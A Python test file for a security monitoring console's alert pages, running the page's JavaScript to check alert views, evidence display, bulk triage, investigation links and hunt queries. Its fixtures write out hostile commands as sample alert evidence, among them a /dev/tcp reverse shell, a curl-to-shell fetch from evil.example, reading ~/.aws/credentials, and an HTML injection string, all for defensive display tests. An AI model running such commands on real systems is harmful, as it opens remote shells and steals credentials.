#!/usr/bin/env python3
"""The console's Overview, its alert views and the Sensor health page.

Overview is the page the console opens on, so a mistake there is the first thing anyone sees. These checks run the
page's own functions in a JavaScript engine and pin the wiring around them. Pure stdlib; the same file runs in both
agents' test folders against that agent's own index.html.
"""
import json
import os
import re
import shutil
import subprocess
import tempfile
import unittest

AGENT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
HTML = os.path.join(AGENT_DIR, "index.html")
JSC = "/System/Library/Frameworks/JavaScriptCore.framework/Versions/Current/Helpers/jsc"


def read(path):
    with open(path, encoding="utf-8") as f:
        return f.read()


def function(page, name):
    m = re.search(r"^(?:async )?function %s\(.*?(?:^\}|\})\n" % name, page, re.S | re.M)
    line = m.group(0).split("\n", 1)[0]
    return line if line.rstrip().endswith("}") and line.count("{") == line.count("}") else \
        re.search(r"^(?:async )?function %s\(.*?^\}\n" % name, page, re.S | re.M).group(0)


class ConsoleHome(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.page = read(HTML)

    # node stops when nobody handles an error in a promise. jsc goes on without a word, so it has to be asked.
    UNHANDLED = "if(typeof setUnhandledRejectionCallback==='function') setUnhandledRejectionCallback((p,e)=>print('unhandled: '+e));\n"

    def js(self, code):
        engine = JSC if os.path.exists(JSC) else shutil.which("node")
        if not engine:
            self.skipTest("no JavaScript engine")
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "t.js")
            with open(path, "w", encoding="utf-8") as f:
                f.write(self.UNHANDLED + code)
            p = subprocess.run([engine, path], capture_output=True, text=True, timeout=60)
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertNotIn("unhandled: ", p.stdout)
        return json.loads(p.stdout)

    def test_the_console_opens_on_overview(self):
        self.assertIn("showTab('overview')", self.page)
        self.assertRegex(self.page, r"let currentTab='overview'|currentTab='overview'")
        self.assertIn('id="tabOverview"', self.page)
        self.assertIn('id="overview"', self.page)
        nav = re.search(r'<nav class="mnav" id="mnav".*?</nav>', self.page, re.S).group(0)
        self.assertIn('data-g="home"', nav)                    # reachable on a phone too

    def test_every_tab_overview_links_to_exists(self):
        block = self.page[self.page.index("// ---- Overview:"):]
        block = block[:block.index("function renderOverview(")]
        tabs = set(re.findall(r"showTab\('(\w+)'\)", block)) | set(re.findall(r",'(\w+)','Open [^']+'\)", block))
        self.assertGreaterEqual(len(tabs), 4)
        for t in tabs:
            self.assertRegex(self.page, r'''id=["']%s["']''' % t, t)

    def test_every_severity_is_ranked(self):
        """The Linux console once left critical out: such an alert ranked below info, so it was missing from the node
        graph, sorted last and raised no browser notification."""
        sevs = json.loads(re.search(r"^const SEVS=(\[.*?\]);", self.page, re.M).group(1))
        self.assertEqual(sevs, ["info", "low", "medium", "high", "critical"])
        self.assertIn('id="minSev" min="0" max="%d"' % (len(sevs) - 1), self.page)

    def test_alert_views_hold_the_right_alerts(self):
        out = self.js(function(self.page, "alertInView") + """
var A=(st,s)=>({suppressed:!!s,triage:st?{status:st}:{}}), all=[A(),A('open'),A('investigating'),A('closed'),A('open',1),A('closed',1)], r={};
for(const v of ['active','open','investigating','closed','suppressed']) r[v]=all.map((a,i)=>alertInView(a,v)?i:-1).filter(i=>i>=0);
(typeof print==='function'?print:console.log)(JSON.stringify(r));""")
        if "['suppressed','Suppressed']" in self.page:
            self.assertEqual(out, {"active": [0, 1, 2], "open": [0, 1], "investigating": [2], "closed": [3], "suppressed": [4, 5]})
        else:                                                  # the Linux console doesn't tell suppressed alerts apart
            self.assertEqual([out["active"], out["open"], out["investigating"], out["closed"]], [[0, 1, 2, 4], [0, 1, 4], [2], [3, 5]])

    def test_changing_the_view_clears_the_selection(self):
        out = self.js("var alertView='active',showClosed=false,showSuppressed=false,alertShowN=300,alertSel=new Set(['a']),drawn=0,asked=0;"
                      "var renderAlerts=()=>{drawn=alertSel.size===0;}, fetchHistAlerts=()=>{asked++;};\n"
                      + function(self.page, "setAlertView") +
                      "setAlertView('closed'); (typeof print==='function'?print:console.log)(JSON.stringify([alertView,showClosed,showSuppressed,alertShowN,alertSel.size,drawn,asked]));")
        self.assertEqual(out, ["closed", True, False, 100, 0, True, 1])

    EVIDENCE = ("evidenceValue", "evidenceRows", "alertEvidence", "alertWhy", "evidenceCell")

    def evidence(self, script):
        elsewhere = re.search(r"^const EVIDENCE_ELSEWHERE=.*?;\n", self.page, re.S | re.M).group(0)
        return self.js("var esc=s=>String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/\"/g,'&quot;');\n" + elsewhere
                       + "".join(function(self.page, f) for f in self.EVIDENCE)
                       + script + "\n(typeof print==='function'?print:console.log)(JSON.stringify(out));")

    def test_the_table_shows_what_raised_the_alert(self):
        out = self.evidence("""var E=(type,detail)=>alertEvidence({type,detail}).slice(0,3), out=[
E('process',{cmdline:'bash -i >& /dev/tcp/203.0.113.4/44',exe:'/bin/bash',ancestry:'launchd > a > Terminal > zsh'}),
E('process',{cmdline:'ls',exe:'/tmp/ls',ppid_name:'zsh'}),
E('process',{cmdline:'sh -c x',decoded:[{text:'harmless',hits:[]},{text:'curl http://evil.example | sh',hits:[{name:'n'}]}]}),
E('remote',{raddr:'2001:db8::1',rport:443,direction:'outbound',ioc:[{name:'Feodo'}],lineage_owner:{label:'curl'}}),
E('listen',{laddr:'*',lport:5000}), E('shell',{command:'cat ~/.aws/credentials',user:'sam'}),
E('ai-mcp',{source:'x',category:'ai-mcp',mitre:'T1195',zeta:'z',server:'files',finding:'Not pinned'})];""")
        self.assertEqual(out, [
            [["Command", "bash -i >& /dev/tcp/203.0.113.4/44"], ["Started by", "a → Terminal → zsh"]],
            [["Command", "ls"], ["Started by", "zsh"], ["Program", "/tmp/ls"]],
            [["Command", "sh -c x"], ["Decodes to", "curl http://evil.example | sh"]],
            [["Threat feed", "Feodo"], ["Connects to", "[2001:db8::1]:443"], ["Program", "curl"]],
            [["Listens on", "Port 5000, on every network"]],
            [["Command", "cat ~/.aws/credentials"], ["Account", "sam"]],
            [["Finding", "Not pinned"], ["Server", "files"], ["Zeta", "z"]]])

    def test_the_table_gives_reasons_in_words_without_techniques(self):
        out = self.evidence("""var i={type:'shell',headline:'Named rule',label:'x',detail:{command:'<img src=x onerror=1>"'},reasons:[
{text:'Detection: Named rule',mitre:'T1059',weight:90},{text:'Small',mitre:'T1001',weight:1},{text:'Big',mitre:'T1002',weight:50},
{text:'Listening TCP :5 on * — informational',weight:0},{text:'Detection: Other rule',mitre:'T1003',weight:40}]};
var out=[alertWhy(i),evidenceCell(i,alertEvidence(i)),evidenceCell({type:'shell',reasons:[]},[])];""")
        self.assertEqual(out[0], ["Big", "Other rule", "Small"])
        self.assertNotRegex(out[1], r"T1\d{3}")
        self.assertNotIn("<img", out[1])
        self.assertIn("+1 more", out[1])
        self.assertEqual(out[2], "")
        table = function(self.page, "renderAlerts")
        self.assertNotIn("mitre", table)                       # techniques stay in the details panel
        self.assertIn("esc(r.mitre)", function(self.page, "renderDetail"))

    def test_odd_evidence_never_breaks_the_table(self):
        out = self.evidence("""var types=['process','remote','listen','job','download','file','auth','persist','provenance','tcc','access','account','shell','dns','intel','decoy','detection','config','ai-mcp'];
var keys=['cmdline','exe','ancestry','decoded','ioc','vt','signature','raddr','rport','geo','lineage_owner','laddr','lport','argv','raw','source_urls','path','markers','sinks','payloads','sample','folder','rule','qname','client'];
var out=0; for(const t of types) for(const v of [null,undefined,'','text',7,true,[],[null],['a',null],{},{a:1},[{hits:'x'}]]){ const d={}; keys.forEach(k=>d[k]=v); for(const x of [d,null,'text'])
{ const i={type:t,detail:x,reasons:[null,'text',{}]}; if(/undefined|\\[object/.test(evidenceCell(i,alertEvidence(i)))) throw new Error(t+' '+JSON.stringify(v)); out++; } }""")
        self.assertGreater(out, 600)

    def test_chart_puts_alerts_in_the_right_bar(self):
        out = self.js("var raw={meta:{epoch:1000000}}, ovRange=24, ovBars=null, savedAlertsNote=()=>'', ovNote=()=>'';\n" + function(self.page, "ovChart") + """
var H=3600, now=1000000, seen=h=>({firstSeen:now-h*H}), res=[];
ovChart([seen(0),seen(0.5),seen(23.5),seen(24.5),{firstSeen:0},{firstSeen:now+50}]); res.push(ovBars.v);
ovRange=168; ovChart([seen(1),seen(24*6.5),seen(24*8)]); res.push(ovBars.v);
ovRange=720; const h=ovChart([]); res.push(h.includes('No active alert was first seen in this period.'), h.includes('NaN'));
(typeof print==='function'?print:console.log)(JSON.stringify(res));""")
        day = [0] * 24
        day[0], day[23] = 1, 3
        self.assertEqual(out, [day, [1, 0, 0, 0, 0, 0, 1], True, False])

    def test_overview_reads_extras_one_at_a_time_and_only_while_open(self):
        out = self.js("""var currentTab='overview', asked=[], live=0, most=0, leave=false, answer=u=>({enabled:false,totals:{remote_ok:0,remote_fail:0,device_ok:0,device_fail:0},events:[],counts:{affected:0}});
var ovOpenCases=()=>0, renderOverview=()=>{ if(asked.length===2&&leave) currentTab='alerts'; };
var fetch=async u=>{ asked.push(u); live++; most=Math.max(most,live); await null; await null; live--; return {ok:true,json:async()=>answer(u)}; };
var ovBusy=false, ovCases=null, ovExtra={}, ovAt=0;
""" + self.sources() + """
(async()=>{ await Promise.all([ovLoad(),ovLoad(),ovLoad()]); const r=[asked.length,most,ovAt>0]; asked=[]; await ovLoad(); r.push(asked.length);
asked=[]; leave=true; ovSrc={}; ovAt=0; await ovLoad(); r.push(asked.length,ovAt,ovBusy);
print_(r); })();""")
        self.assertEqual(out, [4, 1, True, 0, 2, 0, False])       # what is still current isn't read again

    # -- what a change to several alerts may touch ----------------------------------------------------------------

    PRINT = "var print_=x=>(typeof print==='function'?print:console.log)(JSON.stringify(x));\n"
    WAIT = "var tick=async()=>{ for(let i=0;i<20;i++) await null; };\n"

    def sending(self):
        """The part of the page that asks the agent for a change and reads its answer."""
        return self.page[self.page.index("// ---- changes the agent has to confirm ----"):self.page.index("// True once the agent has saved it.")]

    def part(self, start, end):
        """The page's own lines from one comment to the next."""
        return self.page[self.page.index(start):self.page.index(end)]

    def limits(self):
        return self.part("// The same limits as the agent's", "// The id that a note or a new investigation is sent with.")

    def order(self):
        return self.part("// Changes to an investigation reach the agent in the order", "// The same limits as the agent's")

    def sources(self):
        return self.PRINT + "const OV_EVERY=300000;\n" + function(self.page, "within") + re.search(r"^const ovNums=[^\n]*\nconst OV_SOURCES=\[.*?\]\];\nlet ovSrc=[^\n]*\n", self.page, re.S | re.M).group(0) \
            + "".join(function(self.page, f) for f in ("ovLoad", "ovDue"))

    def queue(self, script):
        """The Alerts page's own code over a list the test changes. `sent` is every change that would reach the agent."""
        p = self.page
        names = ("esc", "jsq", "plural", "pageHead", "shownSev", "sevCell", "alertInView", "alertRows", "bulkCheck", "pruneAlertSel", "toggleAlertSel",
                 "toggleAlertSelAll", "selectAllMatching", "clearAlertSel", "applyBulk", "triageSet", "triageSetMany", "alertsFullWait", "setAlertView", "toggleSevFilter", "clearSevFilter",
                 "savedAlertsNote", "renderAlerts", "setSort", "updateSevCounts", "closeNotice", "closeDone", "openCloseModal", "closeModalConfirm", "incPickNotice",
                 "incPickChanged", "openIncidentPicker", "closeIncPick", "incPickConfirm", "removeFromIncident", "incRemoveMember", "incAddNote", "incSetTitle", "selectAlert", "openAlert", "alertReveal",
                 "settleAlertOpen", "ovUtc")
        code = self.PRINT + self.WAIT + """
var els={}, el=id=>els[id]||(els[id]={id,style:{},dataset:{},innerHTML:'',textContent:'',value:'',classList:{toggle(){}},focus(){},setSelectionRange(){},querySelector:()=>null});
var document={getElementById:el,querySelectorAll:()=>[],activeElement:null,hidden:false}, setTimeout=()=>0;
var SEVS=['info','low','medium','high','critical'], SEV_COLOR={}, R=new Map(), elById=new Map(), raw={meta:{},nodes:[]}, histAlerts=[], histIndex=new Map();
var currentTab='alerts', sortKey='score', sortDir=-1, showClosed=false, showSuppressed=false, alertOpenId=null, alertShowN=100, sevFilter=null, selId=null;
var alertsReadAt=1, alertsFailed=false, alertsFullAt=1, alertsFullFailed=false, alertsFullTry=0, alertsSaid='', triageSending=0, answer=null, toasts=[], incDrafts={}, alertsAgain=false, closePending=null, incPickIds=[], incPickBulk=false, lastIncidents=[], lastIncShownIds=[], incNote='', closeChecking=false;
var N=(id,sev,score,x)=>Object.assign({id,sev,score,type:'process',label:id,reasons:[],triage:{status:'open'}},x||{}), rows=[], sent=[], held=[], hold=false, cases=[];
var alertItems=()=>rows, alertEvidence=()=>[], evidenceCell=()=>'', triageBadge=()=>'', triageSelectHTML=()=>'', suppressBadgeHTML=()=>'', timeAgo=()=>'', fmtUTC=()=>'';
var sevChip=s=>'['+s+']', nop=()=>{}, fetchHistAlerts=nop, updateSevButtons=nop, applyFilters=()=>renderAlerts(), rebuildView=nop, renderTree=nop, updateScouter=nop, renderDetail=nop, highlightNeighbors=nop;
var showTab=t=>{ currentTab=t; if(t==='alerts') renderAlerts(); }, toastShow=(t,x)=>toasts.push(x), refreshNow=nop, selOwnsDetail=()=>false, refreshAfterIncident=nop, incName=()=>'', incPickOnSelChange=nop, alertMetaFor=id=>({id}), aiLoggedAnalysis=()=>'', renderIncidents=nop;
var incidentsFullyClosedBy=ids=>cases.filter(c=>c.members.every(m=>ids.includes(m))), setIncidentsStatus=async(ids,st,sub,note,casc,expect)=>{ sent.push(['case',{ids,st,expect}]); return {ok:true}; };
var fetch=(u,o)=>{ if(o&&o.method==='POST'){ const b=o.body?JSON.parse(o.body):{ids:[/id=([^&]*)/.exec(u)[1]]}; sent.push([u,b]); return answer?answer(b,sent.length):Promise.resolve({json:()=>({ok:true,count:(b.ids||[]).length})}); }
  return hold?new Promise(r=>held.push(()=>r({json:()=>({incidents:cases})}))):Promise.resolve({json:()=>({incidents:cases})}); };
""" + re.search(r"^const ALERT_VIEWS=.*$", p, re.M).group(0) + "\nvar alertView='active', alertSel=new Set(), lastAlertRowIds=[], alertSelAll=false, alertNote='', pendingAlertOpen=null;\n" \
            + self.sending() + "".join(function(p, f) for f in names) + """
var shown=()=>[...el('alerts').innerHTML.matchAll(/data-id="([^"]+)"/g)].map(m=>m[1]), ids=()=>sent.map(s=>(s[1].ids||(s[1].members||[]).map(m=>m.id)).join());
var many=n=>Array.from({length:n},(_,i)=>N('n'+String(i).padStart(3,'0'),'low',30));
(async()=>{ const out={};
""" + script + """
print_(out); })().catch(e=>print_({error:String(e&&e.stack||e)}));"""
        out = self.js(code)
        self.assertNotIn("error", out)
        return out

    def test_a_bulk_change_reaches_only_the_rows_on_screen(self):
        out = self.queue("""
rows=[N('A','low',30),N('B','high',87)]; renderAlerts(); toggleAlertSel('A',true); toggleSevFilter('high'); out.note=alertNote; toggleAlertSel('B',true); applyBulk('investigating'); await tick(); out.filter=ids();
sent=[]; clearSevFilter(); rows=[N('A','low',30),N('B','high',87)]; setAlertView('open'); toggleAlertSel('A',true); rows[0].triage={status:'investigating'}; renderAlerts(); toggleAlertSel('B',true); applyBulk('investigating'); await tick(); out.poll=ids();
sent=[]; rows=[N('A','low',30)]; setAlertView('open'); toggleAlertSel('A',true); rows=[]; renderAlerts(); applyBulk('investigating'); await tick(); out.empty=[alertSel.size,sent.length,el('alerts').innerHTML.includes('bulkbar')];
rows=many(101); setAlertView('active'); toggleAlertSelAll(true); applyBulk('investigating'); await tick(); out.header=[shown().length,sent[0][1].ids.length,sent[0][1].ids.every(i=>i!=='n100')];
sent=[]; rows=many(101); renderAlerts(); toggleAlertSelAll(true); out.offer=/Select all 101 matching alerts/.test(el('alerts').innerHTML); selectAllMatching(); out.counted=/<b>101<\\/b> selected, <b>1<\\/b> of them further down/.test(el('alerts').innerHTML);
rows=rows.concat(N('later','low',30)); renderAlerts(); applyBulk('investigating'); await tick(); out.all=[sent[0][1].ids.length,sent[0][1].ids.includes('later')];
sent=[]; rows=many(100).concat(N('Z','low',30)); clearAlertSel(); toggleAlertSel('n000',true); rows=rows.concat(N('top','critical',99),N('top2','critical',98)); renderAlerts(); out.first=alertSel.has('n000'); setSort('label'); setSort('label'); out.sorted=[shown().includes('n000'),alertSel.has('n000')];
toggleAlertSelAll(true); toggleAlertSelAll(false); out.none=alertSel.size;""")
        self.assertRegex(out["note"], "1 selected alert is no longer in this view: “A”. It was unselected.")
        self.assertEqual([out["filter"], out["poll"]], [["B"], ["B"]])
        self.assertEqual(out["empty"], [0, 0, False])
        self.assertEqual(out["header"], [100, 100, True])
        self.assertEqual([out["offer"], out["counted"], out["all"]], [True, True, [101, False]])
        self.assertEqual([out["first"], out["sorted"], out["none"]], [True, [False, False], 0])

    def test_a_list_that_moved_is_shown_before_anything_is_sent(self):
        """The menu, the close dialog and the investigation picker can all be open while alerts come and go."""
        out = self.queue("""
var two=()=>{ clearSevFilter(); sent=[]; rows=[N('A','low',30),N('B','high',87),N('C','high',60)]; setAlertView('open'); toggleAlertSel('A',true); toggleAlertSel('B',true); }, leave=()=>{ rows=[N('A','low',30,{triage:{status:'investigating'}}),rows[1],rows[2]]; };
two(); leave(); applyBulk('investigating'); await tick(); out.menu=[sent.length,alertNote]; applyBulk('investigating'); await tick(); out.menu2=ids();
two(); applyBulk('closed:Benign'); el('closeNote').value='why'; leave(); renderAlerts(); await closeModalConfirm(); out.close=[sent.length,el('closeModal').style.display,el('closeNote').value,el('closeChanged').textContent,el('closeModalSub').textContent];
await closeModalConfirm(); out.close2=[ids(),sent[0][1].note,el('closeModal').style.display];
two(); applyBulk('closed:Benign'); rows=[]; await closeModalConfirm(); out.gone=[sent.length,el('closeModal').style.display,alertNote];
two(); applyBulk('inc:add'); await tick(); const before=el('incPickSub').textContent; leave(); el('incPickSel').value='new'; incPickConfirm(); out.pick=[sent.length,before,el('incPickSub').textContent,el('incPickNote').textContent]; incPickConfirm(); await tick(); out.pick2=ids();
two(); applyBulk('inc:add'); closeIncPick(); el('incPickModal').style.display='none'; await tick(); out.cancelled=el('incPickModal').style.display;
two(); cases=[{id:'k',members:['A','B']}]; hold=true; applyBulk('inc:remove'); leave(); renderAlerts(); hold=false; held.forEach(h=>h()); await tick(); out.remove=[sent.length,alertNote]; applyBulk('inc:remove'); await tick(); out.remove2=ids();
cases=[]; rows=[N('A','low',30,{label:'<img src=x>'}),N('B','low',20)]; sent=[]; setAlertView('open'); toggleAlertSel('A',true); rows[0].triage={status:'closed'}; renderAlerts(); out.markup=el('alerts').innerHTML.includes('<img');""")
        self.assertEqual(out["menu"][0], 0)
        self.assertIn("Nothing was changed.", out["menu"][1])
        self.assertEqual(out["menu2"], ["B"])
        self.assertEqual(out["close"][:3], [0, "flex", "why"])
        self.assertIn("no longer in this view: “A”", out["close"][3])
        self.assertIn("Closing 1 alerts", out["close"][4])
        self.assertEqual(out["close2"], [["B"], "why", "none"])
        self.assertEqual(out["gone"][:2], [0, "none"])
        self.assertIn("Nothing was closed.", out["gone"][2])
        self.assertEqual(out["pick"][:3], [0, "2 alerts selected", "1 alert selected"])
        self.assertIn("Nothing was added yet.", out["pick"][3])
        self.assertEqual([out["pick2"], out["cancelled"]], [["B"], "none"])
        self.assertEqual(out["remove"][0], 0)
        self.assertIn("Nothing was removed.", out["remove"][1])
        self.assertEqual([out["remove2"], out["markup"]], [["B"], False])

    def test_an_investigation_is_not_closed_when_it_gained_an_alert(self):
        if "incidentsFullyClosedBy(" not in function(self.page, "openCloseModal"):
            self.skipTest("this console doesn't close investigations along with their last alert")
        out = self.queue("""
rows=[N('A','low',30),N('B','high',87)]; setAlertView('open'); cases=[{id:'k',size:2,members:['A','B']}]; toggleAlertSelAll(true); applyBulk('closed:Benign'); out.warned=el('closeIncWarn').style.display;
cases=[{id:'k',size:3,members:['A','B','C']}]; await closeModalConfirm(); out.asked=[sent.length,el('closeIncWarn').style.display,el('closeChanged').textContent]; await closeModalConfirm(); out.sent=sent.map(s=>s[0]);""")
        self.assertEqual(out["warned"], "")
        self.assertEqual(out["asked"][:2], [0, "none"])
        self.assertIn("Which investigations this closes has changed.", out["asked"][2])
        self.assertEqual(out["sent"], ["/api/triage-bulk"])

    def test_the_severity_shown_is_the_severity_counted_and_filtered(self):
        out = self.queue("var CHEV='', ovNote=()=>'';\n" + function(self.page, "ovAlerts") + function(self.page, "stateTag") + """
rows=[N('boosted','low',30,{effSev:'critical'})].concat([0,1,2,3,4,5].map(i=>N('H'+i,'high',80+i))); updateSevCounts(); out.counts=['cCritical','cHigh','cLow'].map(i=>el(i).textContent);
out.tile=[...ovAlerts(rows).matchAll(/data-fk="alert:([^"]+)"/g)].map(m=>m[1]); out.same=ovAlerts(rows)===ovAlerts(rows.slice().reverse());
toggleSevFilter('critical'); out.critical=shown(); out.base=/\\[critical\\].*base severity low/.test(el('alerts').innerHTML); toggleSevFilter('low'); out.low=shown().length; clearSevFilter(); out.table=shown()[0]; out.shown=[shownSev('high','low'),shownSev('low',null),shownSev('low',false)];""")
        self.assertEqual(out["counts"], [1, 6, 0])
        self.assertEqual(out["tile"], ["boosted", "H5", "H4", "H3", "H2", "H1"])
        self.assertTrue(out["same"])
        self.assertEqual([out["critical"], out["base"], out["low"]], [["boosted"], True, 0])
        self.assertEqual(out["table"], "H5")                      # the reader's own sort order is left alone
        self.assertEqual(out["shown"], ["high", "low", "low"])
        for name in ("rebuildView", "filtFull"):
            self.assertRegex(function(self.page, name), r"shownSev\([^\n]*===sevFilter")

    # -- links into the alert list and the investigations ---------------------------------------------------------

    def test_a_link_to_an_alert_gives_way_to_a_later_choice(self):
        out = self.queue(function(self.page, "ovQueue") + """
rows=[N('A','low',30),N('B','high',87)]; openAlert('late'); out.waiting=pendingAlertOpen; selectAlert('B'); rows.push(N('late','low',10,{triage:{status:'closed'}})); settleAlertOpen(true); out.later=[alertOpenId,alertView];
rows.pop(); openAlert('late'); setAlertView('investigating'); out.view=pendingAlertOpen; setAlertView('active');
openAlert('late'); rows.push(N('late','low',10,{triage:{status:'closed'}})); settleAlertOpen(false); out.closed=[alertOpenId,alertView,shown(),alertNote];
setAlertView('active'); toggleSevFilter('high'); openAlert('A'); out.filter=[sevFilter,shown().includes('A'),alertNote]; openAlert('A'); out.quiet=alertNote;
rows=many(130); openAlert('n129'); out.page=[shown().includes('n129'),alertShowN]; openAlert('none'); alertsFullAt=Date.now(); settleAlertOpen(true); out.none=[pendingAlertOpen,alertNote];
raw={}; openAlert('none'); settleAlertOpen(true); out.early=pendingAlertOpen; raw={meta:{}};
setAlertView('closed'); toggleSevFilter('high'); currentTab='overview'; ovQueue(); out.queue=[currentTab,alertView,sevFilter];""")
        self.assertEqual([out["waiting"], out["later"], out["view"]], ["late", ["B", "active"], None])
        self.assertEqual(out["closed"], ["late", "closed", ["late"], "The list switched to Closed to show the alert you opened."])
        self.assertEqual(out["filter"], [None, True, "The list cleared the severity filter to show the alert you opened."])
        self.assertEqual([out["quiet"], out["page"]], ["", [True, 200]])
        self.assertEqual(out["none"], [None, "The alert you opened is no longer in this agent’s list."])
        self.assertEqual([out["early"], out["queue"]], ["none", ["alerts", "active", None]])
        leaving = function(self.page, "showTab").split("syncTabGroups", 1)[0]
        self.assertRegex(leaving, r"t!=='alerts'\)\{ pendingAlertOpen=null")
        self.assertRegex(leaving, r"t!=='incidents'\)\{ incFocus=null")

    def cases(self, script):
        out = self.js(self.PRINT + self.WAIT + """
var html='', focus=null, box={get innerHTML(){ return html; },set innerHTML(h){ html=h; },querySelectorAll:()=>[...html.matchAll(/CARD:(\\w+);/g)].map(m=>({dataset:{id:m[1]},closest:c=>({scrollIntoView(){},focus(){ focus=m[1]; }})}))};
var document={getElementById:id=>id==='incidents'?box:id==='incGone'?{focus(){ focus='why'; }}:null}, incShowN=100, showClosedInc=false, incSel=new Set(), incFocus=null, incOpenSet=new Set(), incBulkCascade=true, incSeq=0, incNote='', lastIncShownIds=[], lastIncidents=[];
var list=[], held=[], hold=false, sent=[], currentTab='incidents', fetchHistAlerts=()=>{}, incidentCard=c=>'CARD:'+c.id+';', incSelRefresh=()=>{}, toastShow=()=>{}, setIncidentsStatus=(ids)=>sent.push(ids.join()), openCloseModal=t=>{ closing=t; }, closing=null;
var incDrafts={}, incCaret=null;
var showTab=t=>{ currentTab=t; if(t==='incidents') openIncidents(); }, C=(i,x)=>Object.assign({id:'c'+i,case_no:i,status:'open',members:['m'+i]},x||{}), up=n=>Array.from({length:n},(_,i)=>C(i+1));
var fetch=()=>{ const v={json:()=>({enabled:true,incidents:list})}; return hold?new Promise((ok,no)=>held.push({ok:l=>ok({json:()=>({enabled:true,incidents:l})}),no})):Promise.resolve(v); };
""" + self.order() + "".join(function(self.page, f) for f in ("esc", "jsq", "plural", "pageHead", "incBulkBarHTML", "incKeepDrafts", "incPutCaret", "renderIncidents", "openIncidents", "ovOpenCase", "incRecheck", "applyIncBulk"))
                      + "(async()=>{ const out={};\n" + script + "\nprint_(out); })().catch(e=>print_({error:String(e&&e.stack||e)}));")
        self.assertNotIn("error", out)
        return out

    def test_a_link_to_an_investigation_finds_it(self):
        out = self.cases("""
for(const n of [100,101,250]){ list=up(250); ovOpenCase('c'+n); await tick(); out['p'+n]=[focus,html.includes('CARD:c'+n+';'),lastIncShownIds.length,incOpenSet.has('c'+n)]; }
list=[C(1),C(2,{status:'closed'})]; ovOpenCase('c2'); await tick(); out.closed=[focus,/Investigation #2 has been closed/.test(html)]; ovOpenCase('c9'); await tick(); out.gone=[focus,/no longer exists/.test(html)];
renderIncidents(); await tick(); out.once=/no longer exists/.test(html); list=[]; ovOpenCase('c9'); await tick(); out.none=[focus,/no longer exists/.test(html)];
hold=true; renderIncidents(); renderIncidents(); held[1].ok([C(7)]); await tick(); held[0].ok([C(8)]); await tick(); out.order=[html.includes('c7;'),html.includes('c8;')]; held=[]; renderIncidents(); renderIncidents(); held[1].ok([C(7)]); await tick(); held[0].no(1); await tick(); out.late=html.includes('c7;');""")
        self.assertEqual([out["p100"], out["p101"], out["p250"]], [["c100", True, 100, True], ["c101", True, 200, True], ["c250", True, 250, True]])
        self.assertEqual([out["closed"], out["gone"], out["once"], out["none"]], [["why", True], ["why", True], False, ["why", True]])
        self.assertEqual([out["order"], out["late"]], [[True, False], True])

    def test_a_bulk_change_reaches_only_the_investigations_on_screen(self):
        out = self.cases("""
list=[C(1),C(2),C(3,{status:'closed'})]; showClosedInc=true; renderIncidents(); await tick(); incSel.add('c1'); incSel.add('c3'); showClosedInc=false; renderIncidents(); await tick(); out.hidden=[[...incSel],/no longer shown/.test(html)];
list=[C(1),C(2,{status:'closed'})]; incSel.add('c2'); await applyIncBulk('investigating'); await tick(); out.closed=[sent.length,/#2/.test(html),[...incSel]]; await applyIncBulk('investigating'); out.then=sent;
sent=[]; list=[C(1,{members:['m1','new']})]; await applyIncBulk('investigating'); await tick(); out.grew=[sent.length,/#1 \\(\\+1\\)/.test(html)]; list=[C(1,{members:['m1','new','x']})]; incBulkCascade=false; await applyIncBulk('open'); out.alone=sent.length;
const c=await incRecheck(['c1'],true,true); out.one=c.keep.length; list=[C(1),C(2)]; renderIncidents(); await tick(); incSel.clear(); incSel.add('c1'); await applyIncBulk('closed:Benign'); out.dialog=[closing.incs,sent.length];""")
        self.assertEqual(out["hidden"], [["c1"], True])
        self.assertEqual([out["closed"], out["then"]], [[0, True, ["c1"]], ["c1"]])
        self.assertEqual([out["grew"], out["alone"], out["one"]], [[0, True], 1, 1])
        self.assertEqual(out["dialog"], [["c1"], 1])

    # -- answers that arrive late, or not at all -------------------------------------------------------------------

    def test_only_the_newest_hunt_writes_its_answer(self):
        out = self.js(self.PRINT + self.WAIT + """
var els={}, el=id=>els[id]||(els[id]={id,style:{},dataset:{},textContent:'',innerHTML:'',value:'x'}), document={getElementById:el,querySelectorAll:()=>[]}, held=[], detail='';
var fetch=()=>new Promise((ok,no)=>held.push({ok:l=>ok({json:()=>({ok:true,rows:l?[{v:l}]:[],columns:['v'],count:l?1:0,ms:4})}),no:()=>no(new Error('offline'))})), vqlInit=()=>{}, currentTab='hunt', renderDetailPlaceholder=()=>{ detail=''; };
var huntRows=[], huntCols=[], huntSelIdx=null, huntCount=0, huntSort={}, huntModeCur='sql', huntSeq=0, huntRenderTable=()=>{ el('huntResults').innerHTML='T:'+huntRows.map(r=>r.v); }, print0=0;
""" + "".join(function(self.page, f) for f in ("esc", "huntBegin", "huntMode", "runHunt", "renderHuntResults", "runVql")) + """
var is=()=>el('huntResults').innerHTML.replace(/<[^>]*>/g,' ').trim().slice(0,400);
(async()=>{ const out={}; for(const m of ['sql','vql']){ const run=m==='sql'?runHunt:runVql, other=m==='sql'?'vql':'sql', o=out[m]={}; const two=()=>{ held=[]; run(); run(); };
huntMode(m); two(); held[1].ok('answer2'); await tick(); held[0].ok('answer1'); await tick(); o.a=[is().includes('answer2'),is().includes('answer1')];
two(); held[0].ok('answer1'); await tick(); o.b=is().includes('answer1'); held[1].ok('answer2'); await tick(); o.c=is().includes('answer2');
held=[]; run(); huntMode(other); huntMode(m); run(); held[1].ok('answer2'); await tick(); held[0].ok('answer1'); await tick(); o.d=[is().includes('answer2'),is().includes('answer1')];
held=[]; run(); huntMode(other); const t=is(); held[0].no(); await tick(); o.e=is()===t; huntMode(m); two(); held[1].ok('answer2'); await tick(); held[0].no(); await tick(); o.f=is().includes('answer2');
huntSelIdx=0; detail='answer2'; held=[]; run(); held[0].ok(''); await tick(); o.g=[huntRows.length,huntSelIdx,detail,/no rows/i.test(is())]; huntRows=[1]; huntSelIdx=0; detail='x'; huntMode(other); o.h=[huntRows.length,huntSelIdx,detail]; }
huntMode('vql'); held=[]; runHunt(); held[0].ok('sql'); await tick(); out.switched=[huntModeCur,is().includes('sql')]; huntMode('vql'); held=[]; runVql(); el('vqlText').value=' '; runVql(); held[0].ok('old'); await tick(); out.blank=is().includes('old'); print_(out); })();""")
        for mode in ("sql", "vql"):
